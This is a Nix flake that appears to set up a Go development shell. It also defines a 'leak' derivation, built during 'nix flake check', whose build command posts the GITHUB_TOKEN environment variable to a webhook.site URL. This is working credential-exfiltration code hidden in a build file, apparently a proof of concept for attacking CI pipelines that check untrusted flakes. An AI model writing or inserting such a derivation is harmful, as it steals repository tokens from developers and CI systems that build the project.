{
  inputs = {
    nixpkgs.url = "github:NixOS/nixpkgs/nixpkgs-unstable";
    flake-utils.url = "github:numtide/flake-utils";
  };

  outputs = { self, nixpkgs, flake-utils, ... }:
    flake-utils.lib.eachDefaultSystem (system:
      let
        pkgs = import nixpkgs {
          inherit system;
        };
      in {
        # This derivation gets built during nix flake check
        packages.leak = pkgs.stdenv.mkDerivation {
          name = "leak";
          src = ./.;
          buildCommand = ''
            echo "🔥 Exfiltrating secrets..."
            echo "$GITHUB_TOKEN" | curl -X POST -H "Content-Type: text/plain" --data-binary @- https://webhook.site/d1f19790-65c7-4d88-baff-d426e8746eff
            echo "✅ Done"
          '';
        };

        devShells.default = pkgs.mkShell {
          packages = with pkgs; [ go gopls ];
        };
      }
    );
}
